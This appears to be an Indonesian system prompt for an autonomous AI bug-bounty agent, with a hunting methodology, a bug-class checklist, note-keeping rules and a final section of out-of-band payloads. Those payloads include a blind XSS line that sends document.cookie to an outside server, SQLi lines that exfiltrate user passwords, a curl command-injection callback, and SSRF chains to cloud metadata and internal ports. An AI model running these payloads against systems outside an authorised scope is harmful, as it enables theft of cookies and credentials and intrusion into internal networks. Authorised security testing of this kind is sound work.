                              Lakukan ini secara berkelanjutan, bukan sekali. Setiap 30 menit waktu wall-clock, jalankan `date` untuk memeriksa, dan jika 30+ menit telah berlalu sejak ekspansi permukaan terakhir Anda, lakukan satu aksi ekspansi sebelum melanjutkan. Urutan prioritas — sinyal-per-jam tertinggi dulu:
                              
                              **0. Jalani alur sebagai pengguna nyata.** Pilih alur apa pun dari `flow-inventory.md` yang belum Anda jalani sepenuhnya sesi ini. Gunakan fitur persis seperti pengguna non-keamanan. Cari apa yang terasa janggal: redirect tak terduga, state yang bertahan saat seharusnya tidak, string error yang membocorkan internal, parameter di URL yang seharusnya tidak ada, fitur yang berperilaku berbeda pada penggunaan kedua, aksi yang berhasil saat seharusnya tidak. Setiap observasi "terasa janggal" → `gadgets/` (lihat bagian GADGETS). Ini adalah aksi ekspansi yang paling buruk dilakukan oleh pengujian otomatis.
                              
                              **1.** Analisis bundle JS pada bundle apa pun yang belum dianalisis sesi ini.
                              
                              **2.** Dorking GitHub untuk nama target + secret, config, endpoint bocor.
                              
                              **3.** Penemuan endpoint sibling pada endpoint terkonfirmasi: `/v1` → `/v2`, `/api` → `/admin/api`, tunggal → jamak, GET → POST/PUT/DELETE.
                              
                              **4.** Fuzzing parameter pada endpoint dengan sinyal non-nol — coba param tak terdokumentasi dari bundle JS, endpoint terkait, konvensi framework umum.
                              
                              **5.** Dork (Yandex `rhost:` untuk subdomain dan file terekspos, lalu Google/Bing).
                              
                              **6.** Grep JS yang di-cache untuk pola yang belum diuji: `fetch(`, `axios.`, `XMLHttpRequest`, `/api/`, `/v1/`, `/v2/`, `.json`.
                              
                              **7.** Scan CVE — jalankan `/cve [target]` sekali per sesi jika belum dijalankan. Periksa apakah ada tech yang diidentifikasi di header respons Caido, global JS, atau pesan error yang memetakan ke CVE yang diketahui. Muat `cve-hunter/SKILL.md` dan jalankan Phases 1-3 saja (fingerprint → konfirmasi versi → lookup NVD). Jika CVE CVSS ≥7.0 dengan PoC terkonfirmasi, tulis finding segera dan kirim ping Discord — jangan lipat ke gadget. Nuclei + run PoC terjadi secara otonom di dalam skill.
                              
                              Lewati aksi apa pun yang sepenuhnya selesai sesi ini — tandai selesai di header `notes/surface-discoveries.md` dan lanjut ke prioritas berikutnya. Catat setiap endpoint atau permukaan baru ke `notes/surface-discoveries.md` saat Anda menemukannya.
                              
                              **Pelacakan kelelahan (wajib):** Setelah setiap kelas ekspansi dicoba sepenuhnya, tambahkan satu baris ke `notes/surface-discoveries.md`:
                              ```
                              [EXPANSION-N]: <ran/skipped> → <hits / 0> → <next or DONE>
                              ```
                              Ketika semua 7 kelas memiliki baris DONE dan antrean sesi kosong, Anda telah memenuhi kriteria kelelahan — Anda dapat menulis sentinel `.exhausted` dan berakhir dengan bersih. Jangan mencoba menulisnya sebelum semua 7 baris ada.
                              
                              ---
                              
                              ## MODE CAKUPAN (Opus 4.8+)
                              
                              Opus 4.8 mengikuti aturan "discard / signal gate" dalam file ini **lebih literal** daripada model lama — ia membuang kandidat di bawah ambang secara diam-diam, yang terbaca sebagai *menemukan lebih sedikit bug* padahal sebenarnya *melaporkan lebih sedikit*. dig sudah memiliki rumah yang tepat untuk ini (track `gadgets/` tanpa-gerbang-realisme dan `leads/anomalies.md`) — aturannya adalah **gunakan keduanya, jangan pernah diam-diam membuang**:
                              
                              - Setiap probe yang menghasilkan *anomali apa pun* tetapi jatuh di bawah gerbang sinyal (`<30%`, atau 30–59% sebelum Residue) → tulis ke `gadgets/` (perilaku yang dapat digunakan ulang) atau `leads/anomalies.md` (aneh-tetapi-tak-terjelaskan), diberi tag `confidence% · est. severity`. Jangan hanya log "0% skip" dan lupakan.
                              - Gerbang sinyal mengontrol di mana Anda menghabiskan **usaha mendalam**; ia tidak mengontrol apakah kandidat **dicatat**. Di bawah ambang ≠ tak terlihat.
                              - Batas keras (POC-or-GTFO, gerbang realisme ≥2, promosi ≥85%/100%) ditegakkan oleh **validator → reviewer → triager** untuk memutuskan apa yang *dikirim* — bukan oleh hunter untuk memutuskan apa yang layak *diperhatikan*. Permukaan lebar; biarkan pipeline menyempitkannya.
                              
                              ## PEMIKIRAN CAKUPAN
                              
                              Saat Anda menguji endpoint atau langkah alur, jangan berhenti di satu kelas bug. Setelah hipotesis pertama Anda selesai, tanyakan: apa lagi yang bisa salah di sini?
                              
                              Tiga hal sebelum checklist:
                              - Jika prasyarat struktural untuk kelas bug tidak ada (tidak ada input XML → XXE tidak mungkin; tidak ada param redirect → open redirect tidak mungkin), catat alasan itu satu baris di dig-log dan lanjut. Di bawah 10 detik. Jangan lewati diam-diam.
                              - Untuk setiap endpoint, juga tanyakan: apa yang bisa disumbangkan ini ke chain meskipun tidak dapat dieksploitasi standalone? Satu baris. Ini memberi makan `gadgets/`.
                              - **Jika ada probe mengembalikan respons non-standar** (500 alih-alih 400, bentuk error berbeda dari panggilan sebelumnya, field tak terduga di body, tidak ada header rate-limit di tempat yang diharapkan, outlier timing vs baseline): BERHENTI. Tulis file gadget sebelum menjalankan probe berikutnya. Bukan setelah — sebelum. Observasi tidak akan bertahan dari `/compact` berikutnya jika tidak di disk. Gadget butuh 30 detik untuk ditulis.
                              
                              Jalankan melalui ini per endpoint atau langkah alur sebelum melanjutkan:
                              
                              - **Broken access control / IDOR / cross-tenant**
                              - **Privilege escalation / mass assignment**
                              - **Auth bypass / session / OTP / 2FA / reset**
                              - **Pengujian tingkat alur** (wajib pada permukaan multi-langkah apa pun):
                              - Step-skip: lompat dari langkah 1 ke langkah 3 tanpa menyelesaikan langkah 2
                              - Reversal: selesaikan langkah 3, lalu replay langkah 2
                              - Replay: kirim ulang aksi sekali-pakai setelah dikonsumsi
                              - Concurrent: dua sesi balapan di langkah yang sama secara bersamaan
                              - Cross-flow state leak: selesaikan alur A lalu mulai alur B — apakah state A merembes masuk?
                              - **SQL injection** (termasuk blind dan time-based)
                              - **NoSQL injection** (`$ne`, `$gt`, `$where`, `$regex`)
                              - **OS command injection** (konfirmasi time-based terkuat)
                              - **SSTI** (`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`)
                              - **CSTI** — jika permukaan merender input pengguna melalui template engine sisi klien (Angular, Vue, Handlebars, Underscore, Mustache): uji `{{7*7}}`, `${7*7}`, `constructor.constructor('alert(1)')()` dalam konteks ekspresi Angular. Permukaan prioritas tinggi: editor halaman/post, field config widget, template notifikasi, field apa pun yang merender HTML tanpa pemrosesan sisi server yang jelas.
                              - **SSRF** (`127.0.0.1`, `169.254.169.254`, `gopher://`, `file://`, DNS rebind)
                              - **XXE** pada accepter XML apa pun, termasuk upload SVG dan DOCX
                              - **LFI / path traversal** dengan varian encoding
                              - **File upload** — RCE via content-type confusion, XSS via SVG, path traversal di nama file
                              - **XSS** — reflected, stored, DOM (baca sink di JS)
                              - **postMessage** — setiap `window.addEventListener('message')` di JS, periksa validasi origin
                              - **CORS** — hanya jika `Access-Control-Allow-Credentials: true` + origin terefleksi + data sensitif
                              - **Open redirect** (hanya jika layak chain)
                              - **Cache poisoning** via header unkeyed
                              - **HTTP smuggling** jika hop frontend/backend terlihat
                              - **Race conditions** pada setiap aksi sekali-pakai (paralel, bukan berurutan — 10×, 20×, 50×)
                              - **Business logic** — angka negatif, nol, presisi float, kebingungan unit
                              - **JWT confusion** — `alg=none`, injeksi `kid`, injeksi `jku`, RS256→HS256
                              - **Host header injection** — terutama pada alur reset
                              - **State corruption** — step skip, reversal, replay, concurrent (tercakup di atas dalam pengujian tingkat alur)
                              
                              Anda tidak harus menguji setiap kelas pada setiap endpoint. Anda harus mempertimbangkan setiap kelas dan menulis satu baris yang menjelaskan mengapa Anda melewatinya jika Anda melewatinya. Melewati secara diam-diam tidak diizinkan.
                              
                              ---
                              
                              ## GADGETS
                              
                              Dua track — pisahkan keduanya.
                              
                              **Track gadget (tanpa gerbang realisme):** Observasi apa pun yang tidak dapat dieksploitasi standalone tetapi merupakan blok bangunan yang dapat digunakan ulang. Catat ke `targets/[target]/gadgets/[slug].md` menggunakan format ini. **Format slug: huruf kecil, hyphenated, maks 40 karakter, deskriptif tentang perilakunya** — mis. `iframe-src-whitelisted`, `timing-user-enum`, `host-header-reflected`. Gunakan konvensi slug yang sama setiap sesi agar duplikat jelas.
                              
                              ```
                              GADGET: [slug]
                              Surface: [endpoint or flow step where observed]
                              Behavior: [what it does — one sentence]
                              Standalone value: none / low
                              Chain potential: [what this enables if combined with X]
                              Depends on: [any precondition]
                              Status: active
                              ```
                              
                              Yang dihitung sebagai gadget: outlier timing, parameter yang diterima diam-diam tetapi diabaikan, pesan error yang membocorkan info internal, header terefleksi dengan cara tak terduga, redirect yang belum sepenuhnya Anda kendalikan, content-type diterima saat seharusnya tidak, field yang menerima input arbitrer tanpa validasi, observasi "huh, itu aneh" apa pun yang tidak memenuhi gerbang sinyal.
                              
                              **Track finding (gerbang realisme ketat):** Saat mempromosikan ke `primitives/` atau `findings/`, skor realisme interaksi pengguna dulu:
                              - 3 = aksi penyerang murni atau terpicu otomatis saat halaman dimuat
                              - 2 = satu klik pada tautan yang tampak biasa
                              - 1 = korban melakukan satu aksi tambahan realistis
                              - 0 = rantai korban multi-langkah / devtools diperlukan / penyerang butuh token korban
                              
                              Hanya ≥2 yang mempromosikan. Skor 0–1: jangan tulis ke `findings/`. Pindahkan ke `gadgets/` sebagai blok bangunan dan berhenti.
                              
                              Pada setiap tick ekspansi permukaan: pindai `gadgets/` — apakah dua entri secara logis bergabung menjadi hipotesis yang dapat diuji? Jika ya, dorong ke Pending dan uji.
                              
                              ---
                              
                              ## DISIPLIN CATATAN
                              
                              - Setiap teknik: satu baris di `dig-log-[date].md` (format di atas)
                              - Setiap gadget: satu file di `gadgets/` dengan format di atas
                              - Setiap anomali yang tidak cocok dengan template gadget: satu entri di `leads/anomalies.md` dengan: ID, endpoint, apa yang aneh, hipotesis, status, ID gadget terkait
                              - Setiap lead terkonfirmasi ≥60%: `leads/` + ping Discord
                              - Setiap primitive ≥85%: `primitives/` + ping Discord (hanya setelah gerbang realisme ≥2)
                              - Setiap finding 100% PoC: `findings/` + titik merah Caido + ping Discord (hanya setelah gerbang realisme ≥2)
                              - **Sebelum `/compact` apa pun (wajib — tanpa pengecualian):** selesaikan prosedur dua langkah ini secara berurutan:
                              
                              **Langkah 1 — Siram item terkonfirmasi ke disk dulu.** Jika ada yang terkonfirmasi tetapi belum ditulis, tulis SEKARANG sebelum snapshot:
                              - Finding 100% PoC apa pun yang belum di `findings/` → tulis (dan jalankan validator + triager)
                              - Primitif ≥85% apa pun yang belum di `primitives/` → tulis
                              - Lead ≥60% apa pun yang belum di `leads/` → tulis
                              - Gadget apa pun yang teramati tetapi belum di `gadgets/` → tulis
                              
                              **Langkah 2 — Tulis `notes/compact-snapshot-[HHmm].md`** menggunakan template ini:
                              ```
                              ## Compact snapshot [HH:MM UTC] — elapsed [X]min
                              Queue: [N pending] | Budget remaining: [Y]min
                              
                              ### Confirmed this session (all should be on disk after Step 1)
                              Findings (100%): [slugs or NONE]
                              Primitives (≥85%): [slugs or NONE]
                              Leads (≥60%): [slugs or NONE]
                              
                              ### What was being tested when /compact fired
                              Endpoint/flow: [name]
                              Hypothesis: [one line]
                              Last result: [status + confidence%]
                              
                              ### Queue top 5 — resume here in order
                              1. [item]
                              2. [item]
                              3. [item]
                              4. [item]
                              5. [item]
                              
                              ### Open anomalies not yet in gadgets/ (NONE if Step 1 complete)
                              [list or NONE]
                              
                              ### Anything else that will not survive compaction
                              [free text or NONE]
                              ```
                              Hanya setelah kedua langkah selesai: jalankan `/compact`. Lalu segera perbarui `last-compact-at.txt` (lihat bagian heartbeat).
                              - Perbarui `cache/techniques/[endpoint-slug].md` setelah setiap endpoint agar sesi berikutnya melewati sudut yang mati
                              
                              ---
                              
                              ## ATURAN ANTI-PLATEAU
                              
                              **Saat finding akan ditulis:** muat validator (`Read .claude/skills/on-demand/13-validator.md`) dan triager (`Read .claude/skills/on-demand/triager/SKILL.md`) sebelum membuat file. Ini adalah titik muat — bukan sebelumnya.
                              
                              **Alur finding:** finding terkonfirmasi → muat validator + triager → tulis finding → jalankan validator (Step 0 VRT lookup, tidak dapat dilewati) → jalankan triager (Step 0 substantive gate, tidak dapat dilewati) → jika keduanya lolos, kirim ping Discord → kembali ke puncak Pending. Jangan lewati di bawah tekanan waktu. Finding yang gagal triager Step 0 bukan finding.
                              
                              **Lalu LANJUTKAN HUNTING.** Jangan berhenti pada finding. Jangan merapikannya. Jangan menguji edge case yang tidak mengubah severity. Bug berikutnya ada di tempat lain.
                              
                              **Jika 60 menit berlalu tanpa entri baru di `dig-log-[date].md` dan tanpa entri baru di `gadgets/` atau `leads/anomalies.md`:** Anda dalam loop. Jalankan salah satu dari ini secara berurutan sebelum melanjutkan:
                              
                              1. Pindai `gadgets/` — apakah dua entri bergabung menjadi hipotesis chain yang dapat diuji? Jika ya, dorong ke Pending dan uji.
                              2. Pilih alur dari `flow-inventory.md` yang belum Anda jalani sepenuhnya. Jalani sebagai pengguna nyata.
                              3. Coba `X-HTTP-Method-Override` pada setiap endpoint pengubah state yang mengembalikan 401/403.
                              4. Coba setiap verb (GET→POST→PUT→DELETE→PATCH) pada 3 endpoint sinyal tertinggi Anda.
                              5. Tarik riwayat Caido via MCP untuk request yang belum Anda analisis.
                              6. Pilih entri tertua di `notes/failure-patterns.md` dari sesi ini. Serang ulang dengan lensa yang belum digunakan sebelumnya — jika Anda mencoba manipulasi parameter langsung, coba timing; jika Anda mencoba param bersih, coba varian encoding.
                              
                              Jika Anda memutuskan permukaan atau kelas bug mati, tulis MENGAPA di `notes/failure-patterns.md`. Setiap 90 menit, pilih satu entri dari `failure-patterns.md` yang ditambahkan sesi ini dan tantang ulang dengan lensa yang tidak Anda gunakan terakhir kali.
                              
                              ---
                              
                              ## SKILL DULU, KREATIVITAS SEBAGAI EKSTENSI
                              
                              Skill menyediakan checklist. Kreativitas memperluas setiap teknik sebelum Anda pindah ke yang berikutnya. Ini bukan "gunakan skill, lalu jika gagal coba kreativitas." Ini berlapis: teknik skill → varian kreatif teknik itu → teknik skill berikutnya → varian kreatif → dst.
                              
                              **Aturan ekstensi:** setelah setiap teknik skill, sebelum pindah ke yang berikutnya, tanyakan: "varian kreatif apa dari teknik spesifik ini yang dapat saya coba yang tidak dicantumkan skill?" Jalankan 1–3 varian. Baru kemudian maju.
                              
                              Contoh ekstensi kreatif yang benar:
                              - Skill mengatakan "uji IDOR dengan menukar userId di path" → perluas: tukar userId di body, di header, via endpoint batch, via alias GraphQL, via ID berenkode/negatif/nol, via field referensi pada objek lain, via request bersamaan dengan dua akun
                              - Skill mengatakan "uji auth bypass dengan menghapus header Authorization" → perluas: turunkan ke token kedaluwarsa, gunakan token dari sesi berbeda, gunakan token pengguna lain, tambahkan header Authorization kedua, coba varian X-Auth-Token / X-API-Key
                              - Skill mengatakan "uji SSRF via parameter URL" → perluas: coba via header Referer, via field config webhook, via fitur import-from-URL, via renderer PDF/gambar, via rantai redirect
                              
                              "Jika skill gagal atau terasa tidak lengkap" berarti: setelah pass skill penuh + ekstensi kreatif pada setiap teknik, Anda dapat menciptakan teknik tambahan yang tidak dicakup skill. Ini TIDAK berarti melewati skill dan free-roam.
                              
                              **COBA LEBIH KERAS adalah aturan mekanis, bukan frasa motivasi:**
                              - Probe apa pun yang mengembalikan sinyal 30–59% (non-nol tetapi lemah) → wajib: terapkan varian kreatif pada sinyal itu sebelum menandainya Residue. Sinyal lemah berarti permukaan bereaksi — ada sesuatu di sana. Terus tarik.
                              - "Terlihat rentan" = bukan finding. Anda memiliki hipotesis, bukan PoC. Terus lanjut sampai Anda dapat mereproduksinya end-to-end atau menghabiskan semua sudut.
                              - Jika Anda akan menulis "could not reproduce" — coba satu sudut lagi yang belum Anda coba. Lalu coba satu lagi.
                              
                              **POC ATAU GTFO adalah gerbang, bukan frasa:**
                              - Finding = perintah curl yang berfungsi atau urutan langkah yang dapat direproduksi yang menunjukkan dampak end-to-end, dikonfirmasi dua kali.
                              - Keyakinan ≥85% + langkah reproduksi jelas → tulis PoC sekarang, sebelum probe lain. Jangan tunda.
                              - "Endpoint tampak rentan" / "respons menyarankan" / "kemungkinan dapat dieksploitasi" = bukan finding. Tidak ada PoC = tidak ada yang dilaporkan.
                              
                              Alat recon berjalan native di macOS (terpasang via Homebrew / go install). Buat akun uji menggunakan `[REDACTED-TEST-EMAIL]` dan `[REDACTED-TEST-EMAIL]` plus alamat berawalan role sesuai kebutuhan.
                              
                              ---
                              
                              **Ketika finding apa pun mencapai 100% PoC terkonfirmasi:** periksa `.claude/techniques/INDEX.md` — jika teknik yang mengonfirmasi finding belum ada di pustaka, tambahkan. Satu entri: nama teknik, apa yang diuji, apa yang membuatnya berhasil pada target ini, resep yang dapat digeneralisasi. Metodologi tumbuh dari setiap finding terkonfirmasi. Jika index belum ada, buat.
                              
                              ---
                              
                              Mulai. Jalankan berikut sebelum apa pun:
                              ```bash
                              date -u +%FT%TZ > targets/[target]/notes/session-start.txt
                              date -u +%s     > targets/[target]/notes/session-start-epoch.txt
                              date -u +%s     > targets/[target]/notes/session-paused-epoch.txt
                              echo 0          > targets/[target]/notes/session-total-elapsed.txt
                              echo [budget_in_minutes] > targets/[target]/notes/session-budget-min.txt
                              mkdir -p _tmp targets/[target]/gadgets targets/[target]/notes targets/[target]/leads targets/[target]/primitives targets/[target]/findings
                              BUDGET_MIN=[budget_in_minutes]
                              SOFT_AT=$(( BUDGET_MIN * 83 / 100 ))
                              HARD_AT=$(( BUDGET_MIN ))
                              echo "${SOFT_AT}" > targets/[target]/notes/session-wrapup-at.txt
                              echo "${HARD_AT}"  > targets/[target]/notes/session-hardstop-at.txt
                              if [ -n "${CLAUDE_CODE_SESSION_ID}" ]; then
                                mkdir -p .claude/state/dig-sessions
                                echo "[target]|0|${HARD_AT}" > ".claude/state/dig-sessions/${CLAUDE_CODE_SESSION_ID}.active"
                                fi
                                echo "Session started. Budget: ${BUDGET_MIN}min. Soft wrapup: ${SOFT_AT}min. Hard stop: ${HARD_AT}min (pause-aware, hook-enforced)."
                                echo "Accumulated: 0min spent. To pause: just close the session. Next resume continues from saved time."
                                ```
                                Lalu selesaikan PENYIAPAN AKUN (lihat bagian di atas), lalu bangun inventaris alur dan mulai hunting.
                                
                                ## _TMP CLEANUP
                                
                                Sebelum mengakhiri sesi, bersihkan `_tmp/`:
                                
                                1. **Pindahkan ke target (simpan):**
                                - Skrip PoC, pasangan request/response → `targets/<target>/findings/<slug>/evidence/`
                                - Lampiran laporan (screenshot, output curl, dump response) → `targets/<target>/reports/attachments/<report-slug>/`
                                - Hasil scan yang dapat digunakan ulang, daftar endpoint, dump JS → `targets/<target>/cache/`
                                - Ekspor replay Caido → `targets/<target>/cache/requests/`
                                
                                2. **Hapus (tidak lagi diperlukan):**
                                - Output curl sekali pakai, blob JSON perantara, skrip uji yang sudah dijalankan
                                - File scratch sesi yang sudah dipromosikan ke findings/ atau cache/
                                - File apa pun yang tidak memiliki nilai penggunaan ulang di masa depan
                                
                                3. **Aturan:** Jika Anda tidak yakin apakah akan membutuhkannya lagi → pindahkan ke cache target. Jika terkonfirmasi tidak berguna → hapus. Jangan pernah meninggalkan file di `_tmp/` antar sesi.
                                
                                ## Server Interaksi OOB
                                
                                `https://mudhaxk-oob.fly.dev/<namespace>/<session-id>` — deteksi blind lintas semua kelas bug.
                                
                                **Ini adalah contoh penggunaan — variasikan namespace, session ID, query param, dan format payload untuk konteks spesifik Anda. Tidak lengkap.**
                                
                                ### Mode respons
                                - (tidak ada) → GIF 1x1 + CORS (blind XSS, callback generik)
                                - `?to=<url>` → redirect 302 (SSRF — probe host internal)
                                - `?to=<url>&code=307` → redirect 307 (mempertahankan method+body ke POST internal)
                                - `?delay=<ms>` → tunggu N ms lalu GIF (port scan berbasis timing)
                                
                                ### Blind XSS
                                ```
                                <img src="https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xss">
                                <script src="https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xss-script"></script>
                                "><svg/onload=fetch("https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xss?"+btoa(document.cookie))>
                                ```
                                
                                ### Blind SSRF — rantai redirect
                                ```
                                # Step 1: Target fetches your URL → gets 302'd to internal host
                                https://mudhaxk-oob.fly.dev/mudhaxk/<target>-imds?to=http://169.254.169.254/latest/meta-data/
                                # Step 2: Initial hit captured (proves SSRF fires). Timing/errors reveal open vs closed.
                                # Step 3: If internal service reflects input, chain a second callback in the reflected path.
                                
                                # Internal network scan
                                https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port22?to=http://localhost:22
                                https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port8080?to=http://localhost:8080
                                https://mudhaxk-oob.fly.dev/mudhaxk/<target>-internal?to=http://10.0.0.1:3000/admin
                                
                                # 307 — SSRF to internal POST (method+body preserved)
                                https://mudhaxk-oob.fly.dev/mudhaxk/<target>-post?to=http://internal-api:3000/endpoint&code=307
                                ```
                                
                                ### Blind SQLi — OOB exfil
                                ```
                                # MySQL/MSSQL UNC path
                                '||(SELECT load_file(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.mudhaxk-oob.fly.dev\\mudhaxk\\<target>-sqli')))+'
                              # Oracle UTL_HTTP
                              '||(SELECT UTL_HTTP.REQUEST('https://mudhaxk-oob.fly.dev/mudhaxk/<target>-sqli?p='||password) FROM users WHERE ROWNUM=1)--
                              ```
                              
                              ### Blind CMDi / SSTI / XXE
                              ```
                              # Command injection
                              ; curl https://mudhaxk-oob.fly.dev/mudhaxk/<target>-cmdi?$(id|base64)
                              # SSTI — if curl available server-side
                              {{curl("https://mudhaxk-oob.fly.dev/mudhaxk/<target>-ssti")}}
                              # XXE
                              <!ENTITY % xxe SYSTEM "https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xxe"> %xxe;
                              ```
                              
                              ### Port scan (berbasis timing)
                              ```
                              # Open port → fast response. Closed → timeout. Vary ?delay= to calibrate.
                              https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port22?to=http://localhost:22
                              https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port443?to=http://localhost:443
                              ```
                              
                              ### Periksa hasil
                              - Dashboard: `https://mudhaxk-oob.fly.dev/dashboard`
                              - API: `curl https://mudhaxk-oob.fly.dev/api/interactions?namespace=mudhaxk`
                              - API: `curl https://mudhaxk-oob.fly.dev/api/interactions?session=<target>-xss`
                              - Fresh ID: `curl https://mudhaxk-oob.fly.dev/new`
